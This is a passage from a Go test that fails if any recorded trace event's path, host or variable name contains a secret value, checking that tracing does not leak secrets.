		if strings.Contains(ev.Path, secretVal) || strings.Contains(ev.Host, secretVal) || strings.Contains(ev.VarName, secretVal) {
			t.Fatalf("trace event %d leaked secret material", i)
		}
	}
}
